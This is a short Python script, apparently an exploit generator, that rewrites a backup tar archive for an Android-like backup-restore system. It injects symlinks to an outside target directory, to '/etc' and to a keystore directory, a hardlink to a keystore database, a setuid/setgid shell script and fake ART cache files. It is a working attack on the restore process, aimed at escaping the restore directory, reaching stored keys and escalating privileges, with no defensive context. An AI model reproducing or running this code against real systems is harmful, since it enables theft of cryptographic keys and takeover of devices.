# badbackup.py BACKUP OUT PKG TARGET: BACKUP with entries that AHL does not write: links at the places it makes itself, code, modes. TARGET: a directory outside
import io, os, sys, tarfile
src, out, pkg, target = sys.argv[1:]
a = 'apps/' + pkg
link = {a + '/ce': target, a + '/de': '../../broker/misc/keystore', a + '/root/system': '../../../broker/misc/keystore',
        'broker/evil': target, 'reg/evil': target, 'storage/0/evil': target, 'broker/misc/evil': '/etc', 'keychain/evil': target}
with tarfile.open(src) as i, tarfile.open(out, 'w', format=tarfile.PAX_FORMAT) as o:
    key = None
    for m in i:
        if m.name == 'broker/dalvik-cache' or any(m.name == l or m.name.startswith(l + '/') for l in link): continue
        if m.isfile() and m.name.startswith('broker/misc/keystore/') and m.name.endswith('.sqlite'): key = m.name
        o.addfile(m, i.extractfile(m) if m.isreg() else None)
    def add(name, data=b'x\n', mode=0o600, **k):
        t = tarfile.TarInfo(name); t.mode = mode; t.size = len(data)
        for n, v in k.items(): setattr(t, n, v)
        if t.type != tarfile.REGTYPE: t.size = 0
        o.addfile(t, io.BytesIO(data))
    for n, t in link.items(): add(n, type=tarfile.SYMTYPE, linkname=t)
    add(a + '/prof/tool', b'#!/bin/sh\nid\n', 0o6755)
    if key: add(a + '/prof/key', type=tarfile.LNKTYPE, linkname=key)
    add('reg/hello/oat/x86_64/base.odex'); add('broker/dalvik-cache/x86_64/boot.art'); add('broker/misc/apexdata/com.android.art/dalvik-cache/x86_64/boot.oat')
